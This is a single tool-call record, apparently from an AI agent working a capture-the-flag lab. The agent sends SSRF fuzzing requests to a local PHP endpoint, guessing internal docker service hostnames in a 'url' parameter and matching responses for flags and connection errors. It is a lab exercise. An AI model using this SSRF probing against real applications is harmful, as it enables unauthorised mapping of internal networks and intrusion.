# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":6,"form":{"url":"http://{{params(h)}}:4455/"},"fuzztag":true,"max-body-size":350,"max-requests":25,"method":"POST","regexp-match":"Connection refused|Invalid port|SKU Model Service|flag\\{|404 Not Found|getaddrinfo","timeout":6,"url":"http://127.0.0.1:8081/sku_url.php","variables":{"h":["skumodel2","skumodel-service","skumodel_service","skuservice","sku-service","flag-service","flagmodel","flag-model","php-app","phpapp","apache","skuapi","sku-api","model-service","modelservice","sku_model_service","skuserver","sku-server","backend-service","internal-service","skuprocess","phar","fileserver","webapp","www"]}},"identifier":"docker_names_round2"}
```

